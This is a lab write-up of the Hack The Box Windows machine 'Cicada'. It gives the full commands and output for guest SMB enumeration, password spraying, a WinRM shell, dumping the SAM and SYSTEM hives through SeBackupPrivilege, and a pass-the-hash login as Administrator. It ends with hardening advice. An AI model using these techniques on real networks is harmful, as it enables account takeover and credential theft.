---
title: "Cicada"
date: 2026-03-07
tags: [windows, active-directory, smb, password-spray, SeBackupPrivilege, pass-the-hash]
difficulty: easy
platform: HTB
description: "Beginner-friendly Windows AD box: guest access to SMB leads to a default password, password spraying finds a foothold, and SeBackupPrivilege escalates to Administrator via SAM dump."
summary: "A default password on an open HR share grows into SeBackupPrivilege and the SAM hashes"
featured: false
scene: cicada
chain: ["Guest SMB", "Default creds", "Password spray", "SeBackupPrivilege", "Administrator"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Cicada |
| **OS** | Windows |
| **Difficulty** | Easy |
| **Status** | Retired |

## TL;DR

- The guest account may read the `HR` share, and a letter to new employees holds the default password
- I list all users as guest and try that password on everyone. `michael.wrightson` never changed it
- As Michael I can read the user descriptions. `david.orelious` wrote his password in his own
- David can open the `DEV` share, where a backup script contains the password of `emily.oscars`
- Emily may log in over WinRM and has `SeBackupPrivilege`, so she can copy the registry with the Administrator hash

## Tools Used

nmap, CrackMapExec, smbclient, impacket-lookupsid, impacket-secretsdump, evil-winrm

## Setup

```bash
echo "10.129.102.130 cicada.htb" | sudo tee -a /etc/hosts
```

---

## Recon

```bash
nmap -sC -sV -p53,88,135,139,445,464,593,636,3268,3269,5985 10.129.102.130
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-10-03 18:34:57Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.htb)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.htb)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
61499/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: CICADA-DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_clock-skew: mean: 7h00m00s, deviation: 0s, median: 7h00m00s
```

Kerberos, LDAP and the name `CICADA-DC` tell me this is a domain controller, for the domain `cicada.htb`. There is no website, so I started with the file shares on port 445. Port 5985 is WinRM. I kept that one in mind for later: with the right account it gives me a shell.

---

## Enumeration

### Guest can read the HR share

I first tried the shares without any username.

```bash
crackmapexec smb cicada.htb --shares
```

```
SMB  10.129.102.130  445  CICADA-DC  [*] Windows 10.0 Build 20348 x64 (name:CICADA-DC) (domain:cicada.htb) (signing:True) (SMBv1:False)
SMB  10.129.102.130  445  CICADA-DC  [-] Error getting user: list index out of range
SMB  10.129.102.130  445  CICADA-DC  [-] Error enumerating shares: STATUS_USER_SESSION_DELETED
```

![Anonymous SMB: access denied](/images/writeups/cicada/1.png)

That failed. Windows also has a built-in guest account, which is normally turned off. I tried it with an empty password.

```bash
crackmapexec smb cicada.htb -u guest -p '' --shares
```

```
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\guest:
SMB  10.129.102.130  445  CICADA-DC  [*] Enumerated shares
SMB  10.129.102.130  445  CICADA-DC  Share           Permissions     Remark
SMB  10.129.102.130  445  CICADA-DC  -----           -----------     ------
SMB  10.129.102.130  445  CICADA-DC  ADMIN$                          Remote Admin
SMB  10.129.102.130  445  CICADA-DC  C$                              Default share
SMB  10.129.102.130  445  CICADA-DC  DEV
SMB  10.129.102.130  445  CICADA-DC  HR              READ
SMB  10.129.102.130  445  CICADA-DC  IPC$            READ            Remote IPC
SMB  10.129.102.130  445  CICADA-DC  NETLOGON                        Logon server share
SMB  10.129.102.130  445  CICADA-DC  SYSVOL                          Logon server share
```

![Guest login: HR share readable](/images/writeups/cicada/2.png)

Guest works here. `HR` and `DEV` are not standard shares, and `HR` is open to me.

```bash
smbclient //cicada.htb/HR
```

```
smb: \> dir
  .                                   D        0  Thu Mar 14 12:29:09 2024
  ..                                  D        0  Thu Mar 14 12:21:29 2024
  Notice from HR.txt                  A     1266  Wed Aug 28 17:31:48 2024

                4168447 blocks of size 4096. 472303 blocks available
smb: \> get "Notice from HR.txt"
```

![HR share contents](/images/writeups/cicada/3.png)

It is a letter for new employees:

```
Dear new hire!

Welcome to Cicada Corp! We're thrilled to have you join our team. As part of our
security protocols, it's essential that you change your default password to something
unique and secure.

Your default password is: Cicada$M6Corpb*@Lp#nZp!8

To change your password:

1. Log in to your Cicada Corp account using the provided username and the default
   password mentioned above.
2. Once logged in, navigate to your account settings or profile settings section.
3. Look for the option to change your password. This will be labeled as "Change Password".
4. Follow the prompts to create a new password. Make sure your new password is strong,
   containing a mix of uppercase letters, lowercase letters, numbers, and special characters.
5. After changing your password, make sure to save your changes.

Remember, your password is a crucial aspect of keeping your account secure. Please do
not share your password with anyone, and ensure you use a complex password.

If you encounter any issues or need assistance with changing your password, don't hesitate
to reach out to our support team at support@cicada.htb.

Thank you for your attention to this matter, and once again, welcome to the Cicada Corp team!

Best regards,
Cicada Corp
```

The letter looks like a template, so probably every new employee starts with this password and has to change it themselves. There is a good chance that someone forgot.

### Guest can also list every user

I had a password but no names to try it on. In Windows every account has a security identifier (SID). It is the SID of the domain with a number behind it, and that number goes up with each new account. `lookupsid` asks the server for the name behind one number after another. Guest is allowed to ask.

```bash
impacket-lookupsid 'cicada.htb/guest'@cicada.htb -no-pass
```

```
[*] Brute forcing SIDs at cicada.htb
[*] StringBinding ncacn_np:cicada.htb[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-917908876-1423158569-3159038727
498: CICADA\Enterprise Read-only Domain Controllers (SidTypeGroup)
500: CICADA\Administrator (SidTypeUser)
501: CICADA\Guest (SidTypeUser)
502: CICADA\krbtgt (SidTypeUser)
512: CICADA\Domain Admins (SidTypeGroup)
513: CICADA\Domain Users (SidTypeGroup)
514: CICADA\Domain Guests (SidTypeGroup)
515: CICADA\Domain Computers (SidTypeGroup)
516: CICADA\Domain Controllers (SidTypeGroup)
517: CICADA\Cert Publishers (SidTypeAlias)
518: CICADA\Schema Admins (SidTypeGroup)
519: CICADA\Enterprise Admins (SidTypeGroup)
520: CICADA\Group Policy Creator Owners (SidTypeGroup)
521: CICADA\Read-only Domain Controllers (SidTypeGroup)
522: CICADA\Cloneable Domain Controllers (SidTypeGroup)
525: CICADA\Protected Users (SidTypeGroup)
526: CICADA\Key Admins (SidTypeGroup)
527: CICADA\Enterprise Key Admins (SidTypeGroup)
553: CICADA\RAS and IAS Servers (SidTypeAlias)
571: CICADA\Allowed RODC Password Replication Group (SidTypeAlias)
572: CICADA\Denied RODC Password Replication Group (SidTypeAlias)
1000: CICADA\CICADA-DC$ (SidTypeUser)
1101: CICADA\DnsAdmins (SidTypeAlias)
1102: CICADA\DnsUpdateProxy (SidTypeGroup)
1103: CICADA\Groups (SidTypeGroup)
1104: CICADA\john.smoulder (SidTypeUser)
1105: CICADA\sarah.dantelia (SidTypeUser)
1106: CICADA\michael.wrightson (SidTypeUser)
1108: CICADA\david.orelious (SidTypeUser)
1109: CICADA\Dev Support (SidTypeGroup)
1601: CICADA\emily.oscars (SidTypeUser)
```

![lookupsid output](/images/writeups/cicada/4.png)

I only need the users, so I ran it again, kept the lines with `SidTypeUser` and cut out everything around the name.

```bash
impacket-lookupsid 'cicada.htb/guest'@cicada.htb -no-pass \
  | grep 'SidTypeUser' \
  | sed 's/.*\\\(.*\) (SidTypeUser)/\1/' > users.txt
```

![users.txt created](/images/writeups/cicada/5.png)

### One password, every user

Trying one password on many accounts is called password spraying. Every account gets only one wrong try, so the chance of locking someone out is much smaller than when I try many passwords on one account.

```bash
crackmapexec smb cicada.htb -u users.txt -p 'Cicada$M6Corpb*@Lp#nZp!8'
```

```
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\Administrator:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\Guest:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\krbtgt:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\CICADA-DC$:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\john.smoulder:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [-] cicada.htb\sarah.dantelia:Cicada$M6Corpb*@Lp#nZp!8 STATUS_LOGON_FAILURE
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

![Password spray: michael.wrightson hits](/images/writeups/cicada/6.png)

`michael.wrightson` still uses the default password. CrackMapExec stops at the first hit, so this run says nothing about David and Emily.

### A mistake in my own notes

I wanted to know which shares Michael can open. My screenshot shows what I really typed:

```bash
crackmapexec smb cicada.htb -u michael -p '' --shares
```

```
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\michael:
```

![CrackMapExec with the username michael and an empty password, showing the same shares as guest](/images/writeups/cicada/7.png)

That is not his username, and there is no password. The server still answered with a green `[+]` and exactly the shares guest had. With the guest account turned on, Windows lets an unknown name in as guest. So this was never a test of Michael's account, only guest with another name on it.

It did not change the route, because the next step does use his real login.

### A password in a description field

A normal domain user may read almost everything about other users. I asked for the list as Michael.

```bash
crackmapexec smb cicada.htb -u michael.wrightson -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
```

```
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
SMB  10.129.102.130  445  CICADA-DC  [*] Trying to dump local users with SAMRPC protocol
SMB  10.129.102.130  445  CICADA-DC  [+] Enumerated domain user(s)
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\Administrator          Built-in account for administering the computer/domain
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\Guest                  Built-in account for guest access to the computer/domain
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\krbtgt                 Key Distribution Center Service Account
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\john.smoulder
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\sarah.dantelia
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\michael.wrightson
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\david.orelious         Just in case I forget my password is aRt$Lp#7t*VQ!3
SMB  10.129.102.130  445  CICADA-DC  cicada.htb\emily.oscars
```

![AD users: david.orelious has password in description](/images/writeups/cicada/8.png)

David left himself a reminder. The description field looks private, but every user in the domain can read it.

---

## Foothold: from David to Emily

### A backup script on the DEV share

`DEV` was closed to guest, so I checked whether David can open it.

```bash
crackmapexec smb cicada.htb -u david.orelious -p 'aRt$Lp#7t*VQ!3' --shares
```

```
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\david.orelious:aRt$Lp#7t*VQ!3
SMB  10.129.102.130  445  CICADA-DC  [*] Enumerated shares
SMB  10.129.102.130  445  CICADA-DC  Share           Permissions     Remark
SMB  10.129.102.130  445  CICADA-DC  -----           -----------     ------
SMB  10.129.102.130  445  CICADA-DC  ADMIN$                          Remote Admin
SMB  10.129.102.130  445  CICADA-DC  C$                              Default share
SMB  10.129.102.130  445  CICADA-DC  DEV             READ
SMB  10.129.102.130  445  CICADA-DC  HR              READ
SMB  10.129.102.130  445  CICADA-DC  IPC$            READ            Remote IPC
SMB  10.129.102.130  445  CICADA-DC  NETLOGON        READ            Logon server share
SMB  10.129.102.130  445  CICADA-DC  SYSVOL          READ            Logon server share
```

![David has READ on DEV share](/images/writeups/cicada/9.png)

He can, and there is one file in it.

```bash
smbclient //cicada.htb/DEV -U 'david.orelious%aRt$Lp#7t*VQ!3'
```

```
smb: \> ls
  .                                   D        0  Thu Mar 14 12:31:39 2024
  ..                                  D        0  Thu Mar 14 12:21:29 2024
  Backup_script.ps1                   A      601  Wed Aug 28 17:28:22 2024

                4168447 blocks of size 4096. 471151 blocks available
smb: \> get Backup_script.ps1
```

![DEV share: Backup_script.ps1 found](/images/writeups/cicada/10.png)

```powershell
$sourceDirectory = "C:\smb"
$destinationDirectory = "D:\Backup"

$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
$credentials = New-Object System.Management.Automation.PSCredential($username, $password)
$dateStamp = Get-Date -Format "yyyyMMdd_HHmmss"
$backupFileName = "smb_backup_$dateStamp.zip"
$backupFilePath = Join-Path -Path $destinationDirectory -ChildPath $backupFileName
Compress-Archive -Path $sourceDirectory -DestinationPath $backupFilePath
Write-Host "Backup completed successfully. Backup file saved to: $backupFilePath"
```

The script turns a password into a `SecureString`, which sounds safe, but the password itself is on the same line. The strange part is that the script never uses it. `$credentials` does not come back after it is made, so Emily's password is in here for nothing.

### Emily can log in

I checked her shares first.

```bash
crackmapexec smb cicada.htb -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt' --shares
```

```
SMB  10.129.102.130  445  CICADA-DC  [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt
SMB  10.129.102.130  445  CICADA-DC  [*] Enumerated shares
SMB  10.129.102.130  445  CICADA-DC  Share           Permissions     Remark
SMB  10.129.102.130  445  CICADA-DC  -----           -----------     ------
SMB  10.129.102.130  445  CICADA-DC  ADMIN$          READ            Remote Admin
SMB  10.129.102.130  445  CICADA-DC  C$              READ,WRITE      Default share
SMB  10.129.102.130  445  CICADA-DC  DEV
SMB  10.129.102.130  445  CICADA-DC  HR              READ
SMB  10.129.102.130  445  CICADA-DC  IPC$            READ            Remote IPC
SMB  10.129.102.130  445  CICADA-DC  NETLOGON        READ            Logon server share
SMB  10.129.102.130  445  CICADA-DC  SYSVOL          READ            Logon server share
```

![Emily: ADMIN$ access confirmed](/images/writeups/cicada/11.png)

`ADMIN$` and `C$` are open to her, and those are not for normal users. That made her worth trying on the WinRM port I had saved from the scan.

```bash
evil-winrm -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt' -i cicada.htb
```

```
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Documents>
```

![Evil-WinRM shell as Emily](/images/writeups/cicada/12.png)

`user.txt` is on her desktop.

![user.txt captured](/images/writeups/cicada/userflag.png)

---

## Privilege Escalation: SeBackupPrivilege

### What this account is allowed to do

```
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

![SeBackupPrivilege enabled](/images/writeups/cicada/priv.png)

### Why this leads to Administrator

A backup program has to read every file, also files its user normally may not open. That is what `SeBackupPrivilege` is for: Windows skips the permission check when reading. Whoever has it can copy the most protected files on the machine.

The most interesting ones are two parts of the registry. `SAM` holds the password hashes of the local accounts. They are encrypted with a key that is stored in `SYSTEM`, so I needed both.

### Copy the registry and read the hash

```powershell
reg save hklm\system system
reg save hklm\sam sam
download sam
download system
```

![SAM and SYSTEM downloaded](/images/writeups/cicada/13.png)

Back on my own machine I combined the two.

```bash
impacket-secretsdump -sam sam -system system local
```

```
[*] Target system bootKey: 0x3c2b033757a49110a9ee680b46e8d620
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Cleaning up...
```

### Why a local hash works on a domain controller

This step is less obvious than it looks. On a domain controller the domain accounts are not in `SAM`, but in a database called `NTDS.dit`. The Administrator in `SAM` is a separate account that only exists to repair the machine.

It worked anyway, most likely because both accounts have the same password. On a domain where they differ, I would have to use the same privilege to copy `NTDS.dit`.

### Log in with the hash

Windows accepts the NT hash in place of the password, so I did not have to crack it.

```bash
evil-winrm -u Administrator -H 2b87e7c93a3e8a0ea4a581937016f341 -i cicada.htb
```

```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        10/3/2025  11:31 AM             34 root.txt
```

![root.txt as Administrator](/images/writeups/cicada/root.png)

---

## Lessons Learned

Nothing on this box needed an exploit. It is a chain of passwords that people left in the wrong place: a letter, a description field and a script. Each one opened the door to the next, so with every new account I looked again at what it could read.

I also learned to read the username in my own command. A green `[+]` means that the server accepted the login, not that I am the user I had in mind.

If this were a real network, I would advise the owner to:

- Turn off the guest account, which gave me both the letter and the list of users
- Give every new employee a unique password that has to be changed at the first login
- Search the description fields and scripts for passwords, and change every password that turns up
- Give backup rights to a separate account that cannot log in over WinRM

## References

- [Microsoft: SeBackupPrivilege](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)
- [Microsoft: how security identifiers work](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-identifiers)
- [Microsoft: the separate administrator account of a domain controller](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/reset-directory-services-restore-mode-admin-pwd)
- [HackTricks: abusing privileged groups and tokens](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.html)
- [Impacket](https://github.com/fortra/impacket) and [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
